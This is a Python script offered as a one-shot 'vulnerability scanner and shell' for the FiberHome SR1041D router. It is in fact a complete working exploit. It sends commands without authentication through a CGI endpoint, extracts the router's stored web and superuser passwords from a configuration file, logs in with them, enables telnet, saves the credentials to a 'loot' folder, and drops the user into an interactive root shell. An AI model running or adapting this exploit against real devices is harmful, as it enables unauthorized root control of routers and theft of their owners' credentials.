#!/usr/bin/env python3
import argparse
import base64
import getpass
import hashlib
import html
import json
import os
import re
import socket
import subprocess
import sys
import urllib.parse
import urllib.request
from datetime import datetime
from pathlib import Path

ROOT = Path(__file__).resolve().parent
sys.path.insert(0, str(ROOT))
import fh

UA = fh.UA
CONFIG_PATH = "/var/InternetGatewayDevice/DeviceInfo/X_FH_Account/X_FH_WebUserInfo/property.conf"
ACCOUNT_FIELDS = [
    "WebSuperUsername",
    "WebSuperPassword",
    "WebUsername",
    "WebPassword",
    "Enable",
]


def normalize_target(value):
    if "://" not in value:
        value = "http://" + value
    parts = urllib.parse.urlsplit(value)
    if not parts.hostname:
        raise ValueError("invalid target")
    return "%s://%s" % (parts.scheme, parts.netloc), parts.hostname


def clean_text(value):
    value = html.unescape(value)
    value = re.sub(r"(?i)<br\s*/?>", "\n", value)
    value = re.sub(r"<[^>]+>", "", value)
    return value.strip()


def rce_exec(base, command, timeout):
    target = base.rstrip("/") + "/cgi-bin/shortcut_telnet.cgi?" + urllib.parse.quote(command, safe="")
    req = urllib.request.Request(target, headers={"User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            return response.status, clean_text(response.read().decode("utf-8", "replace"))
    except Exception as exc:
        return "ERR", repr(exc)


def parse_accounts(raw):
    tokens = re.findall(r"[\x20-\x7e]+", raw.decode("latin-1", "replace"))
    if "Enable" in tokens:
        start = tokens.index("Enable")
        try:
            start = tokens.index("Subscriber", start) + 1
        except ValueError:
            start = start + 1
        values = tokens[start:start + len(ACCOUNT_FIELDS)]
        if len(values) == len(ACCOUNT_FIELDS):
            return dict(zip(ACCOUNT_FIELDS, values))
    return {}


def decode_config(output):
    joined = "".join(output.split())
    candidates = [joined]
    candidates.extend(re.findall(r"[A-Za-z0-9+/=]{64,}", output))
    for candidate in candidates:
        candidate = candidate.rstrip("=")
        candidate += "=" * (-len(candidate) % 4)
        try:
            raw = base64.b64decode(candidate, validate=False)
        except Exception:
            continue
        if parse_accounts(raw):
            return raw
    return b""


def extract_config(base, timeout):
    for command in ("base64 %s" % CONFIG_PATH, "cat %s | base64" % CONFIG_PATH):
        status, output = rce_exec(base, command, timeout)
        if status == "ERR":
            continue
        raw = decode_config(output)
        if raw:
            return raw, output
    return b"", ""


def check_telnet(host, timeout=3):
    try:
        with socket.create_connection((host, 23), timeout=timeout):
            return True
    except OSError:
        return False


def enable_telnet(base, key, timeout):
    target = base.rstrip("/") + "/telnet?enable=1&key=" + urllib.parse.quote(key, safe="")
    req = urllib.request.Request(target, headers={"User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            return response.status, clean_text(response.read().decode("utf-8", "replace"))
    except Exception as exc:
        return "ERR", repr(exc)


def web_login(base, username, password, timeout):
    fh.set_base(base)
    status, body = fh.call("get_refresh_sessionid", timeout=timeout)
    if status == "ERR":
        return {"success": False, "error": body}
    try:
        sessionid = json.loads(body).get("sessionid")
    except (ValueError, AttributeError):
        return {"success": False, "error": body}
    if not sessionid:
        return {"success": False, "error": body}
    params = {
        "username": username,
        "loginpd": hashlib.sha256(password.encode()).hexdigest(),
        "port": 0,
        "sessionid": sessionid,
    }
    status, body = fh.call("do_login", params, post=True, timeout=timeout)
    if status == "ERR":
        return {"success": False, "error": body}
    try:
        data = json.loads(body)
    except ValueError:
        return {"success": False, "error": body}
    result = data.get("login_result")
    return {
        "success": str(result) == "0",
        "login_result": result,
        "sessionid": sessionid,
        "response": data,
    }


def login_candidates(args, accounts):
    seen = set()
    result = []
    if args.web_user and args.web_password:
        result.append((args.web_user, args.web_password, "provided"))
        seen.add((args.web_user, args.web_password))
    if args.web_user and not args.web_password:
        for user_field, pass_field in (("WebUsername", "WebPassword"), ("WebSuperUsername", "WebSuperPassword")):
            if accounts.get(user_field) == args.web_user:
                pair = (accounts[user_field], accounts.get(pass_field, ""))
                if pair[1] and pair not in seen:
                    result.append((pair[0], pair[1], "config"))
                    seen.add(pair)
    for user_field, pass_field in (("WebUsername", "WebPassword"), ("WebSuperUsername", "WebSuperPassword")):
        user = accounts.get(user_field)
        password = accounts.get(pass_field)
        if not user or not password:
            continue
        pair = (user, password)
        if pair in seen:
            continue
        result.append((user, password, "config"))
        seen.add(pair)
    return result


def ask(prompt):
    try:
        return input(prompt).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        return ""


def ask_secret(prompt):
    try:
        if sys.stdin.isatty():
            return getpass.getpass(prompt)
        return input(prompt).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        return ""


def write_private(path, data):
    if isinstance(data, bytes):
        path.write_bytes(data)
    else:
        path.write_text(data, encoding="utf-8")
    path.chmod(0o600)


def telnet_shell(host, password, key):
    env = os.environ.copy()
    env["TARGET_PASS"] = password
    env["TARGET_USER"] = "root"
    if key:
        env["TELNET_KEY"] = key
    return subprocess.call([str(ROOT / "scripts" / "target_shell.sh"), host], env=env)


def rce_shell(base, host, timeout):
    print("RCE shell: commands run as root. Type exit to quit.")
    while True:
        try:
            line = input("rce@%s:/# " % host)
        except EOFError:
            print()
            return 0
        except KeyboardInterrupt:
            print()
            return 0
        if not line.strip():
            continue
        if line.strip() in ("exit", "quit"):
            return 0
        status, output = rce_exec(base, line, timeout)
        if output:
            print(output)
        if status == "ERR":
            print("[-] %s" % output, file=sys.stderr)


def main():
    parser = argparse.ArgumentParser(description="FiberHome SR1041D one-shot vulnerability scanner and shell")
    parser.add_argument("target", nargs="?", help="router IP or URL")
    parser.add_argument("-i", "--interactive", action="store_true", help="prompt for missing values")
    parser.add_argument("--web-user", "--username", dest="web_user", help="Web username")
    parser.add_argument("--web-password", "--password", dest="web_password", help="Web password")
    parser.add_argument("--root-password", "--root-pass", dest="root_password", help="root/telnet password")
    parser.add_argument("--telnet-key", help="device telnet enable key")
    parser.add_argument("--loot", default="loot", help="local output directory")
    parser.add_argument("--timeout", type=int, default=15, help="HTTP timeout")
    parser.add_argument("--show-secrets", action="store_true", help="print extracted passwords")
    shell_group = parser.add_mutually_exclusive_group()
    shell_group.add_argument("--shell", dest="shell", action="store_true", default=None, help="open a shell after scanning")
    shell_group.add_argument("--no-shell", dest="shell", action="store_false", help="do not open a shell")
    args = parser.parse_args()
    interactive = args.interactive or args.target is None
    if interactive and not args.target:
        while True:
            args.target = ask("请输入路由器 IP: ")
            if args.target:
                break
            print("IP 不能为空")
            if not sys.stdin.isatty():
                parser.error("target is required")
    if not args.target:
        parser.error("target is required")

    base, host = normalize_target(args.target)
    web_user = args.web_user or os.environ.get("ROUTER_USER")
    web_password = args.web_password or os.environ.get("ROUTER_PASS")
    root_password = args.root_password or os.environ.get("TARGET_PASS")
    telnet_key = args.telnet_key or os.environ.get("TELNET_KEY")
    if interactive and web_user and not web_password:
        web_password = ask_secret("Web 密码: ")

    stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
    slug = re.sub(r"[^A-Za-z0-9_.-]+", "_", host)
    loot_dir = Path(args.loot).expanduser() / ("%s-%s" % (slug, stamp))
    loot_dir.mkdir(parents=True, exist_ok=False)
    loot_dir.chmod(0o700)

    report = {
        "target": base,
        "host": host,
        "timestamp": datetime.now().isoformat(timespec="seconds"),
        "findings": {},
    }
    print("[+] target: %s" % base)

    fh.set_base(base)
    status, body = fh.call("get_web_config", timeout=args.timeout)
    info = None
    if status != "ERR":
        try:
            info = json.loads(body)
        except ValueError:
            info = None
    if info:
        report["findings"]["info_leak"] = {"vulnerable": True, "data": info}
        write_private(loot_dir / "web_config.json", json.dumps(info, ensure_ascii=False, indent=2) + "\n")
        print("[+] info leak: %s %s %s" % (info.get("modeName", "?"), info.get("SoftwareVersion", "?"), info.get("operatorsname", "?")))
    else:
        report["findings"]["info_leak"] = {"vulnerable": False, "status": status, "body": body[:500]}
        print("[-] info leak: no response")

    marker = "AUTOPWN_%s" % os.urandom(6).hex()
    rce_status, rce_output = rce_exec(base, "echo %s" % marker, args.timeout)
    rce_ok = rce_status != "ERR" and marker in rce_output
    report["findings"]["rce"] = {
        "vulnerable": rce_ok,
        "status": rce_status,
        "sample": rce_output[:300],
    }
    print("[+] pre-auth rce" if rce_ok else "[-] pre-auth rce: no marker")

    telnet_enabled = False
    if telnet_key:
        enable_status, enable_output = enable_telnet(base, telnet_key, args.timeout)
        telnet_enabled = enable_status != "ERR"
        report["findings"]["telnet_enable"] = {
            "attempted": True,
            "status": enable_status,
            "body": enable_output[:300],
        }
    telnet_open = check_telnet(host)
    report["findings"]["telnet"] = {"open": telnet_open, "enabled": telnet_enabled}
    print("[+] telnet: open" if telnet_open else "[-] telnet: closed")

    accounts = {}
    if rce_ok:
        raw_config, config_output = extract_config(base, args.timeout)
        if raw_config:
            accounts = parse_accounts(raw_config)
            write_private(loot_dir / "property.conf", raw_config)
            write_private(loot_dir / "property.conf.b64", base64.b64encode(raw_config))
            report["findings"]["config"] = {
                "extracted": True,
                "accounts": accounts,
            }
            print("[+] config: extracted %d fields" % len(accounts))
        else:
            report["findings"]["config"] = {"extracted": False, "sample": config_output[:500]}
            print("[-] config: extraction failed")

    if interactive and not accounts and not (web_user and web_password):
        web_user = ask("Web 用户名（留空跳过 Web 登录）: ")
        if web_user:
            web_password = ask_secret("Web 密码: ")
    args.web_user = web_user
    args.web_password = web_password

    login_result = None
    candidates = login_candidates(args, accounts)
    for username, password, source in candidates:
        result = web_login(base, username, password, args.timeout)
        result["user"] = username
        result["source"] = source
        login_result = result
        if result.get("success"):
            print("[+] web login: %s" % username)
            break
    if login_result is None:
        report["findings"]["web_login"] = {"attempted": False}
        print("[-] web login: no credentials")
    else:
        report["findings"]["web_login"] = login_result
        if not login_result.get("success"):
            print("[-] web login: failed")

    if accounts:
        lines = ["%s: %s" % (field, accounts.get(field, "")) for field in ACCOUNT_FIELDS]
        write_private(loot_dir / "credentials.txt", "\n".join(lines) + "\n")
        if args.show_secrets:
            print("\n".join(lines))
        else:
            print("[+] credentials saved: %s" % (loot_dir / "credentials.txt"))

    summary = [
        "target: %s" % base,
        "timestamp: %s" % report["timestamp"],
        "info leak: %s" % bool(info),
        "rce: %s" % rce_ok,
        "telnet open: %s" % telnet_open,
        "config: %s" % bool(accounts),
        "web login: %s" % bool(login_result and login_result.get("success")),
    ]
    write_private(loot_dir / "findings.txt", "\n".join(summary) + "\n")
    write_private(loot_dir / "report.json", json.dumps(report, ensure_ascii=False, indent=2) + "\n")
    print("[+] loot: %s" % loot_dir)

    interactive_shell = args.shell if args.shell is not None else sys.stdin.isatty()
    if not interactive_shell:
        return 0
    if interactive and not root_password and (rce_ok or telnet_open or telnet_key):
        label = "root/telnet 密码（留空用 RCE shell）: " if rce_ok else "root/telnet 密码（留空跳过 shell）: "
        root_password = ask_secret(label)
    if root_password and (telnet_open or telnet_key):
        print("[+] opening telnet shell")
        code = telnet_shell(host, root_password, telnet_key)
        if code == 0:
            return 0
        if rce_ok:
            print("[+] falling back to RCE shell")
            return rce_shell(base, host, args.timeout)
        return code
    if rce_ok:
        return rce_shell(base, host, args.timeout)
    if root_password:
        return telnet_shell(host, root_password, telnet_key)
    print("[-] no shell: rce unavailable and no root password")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
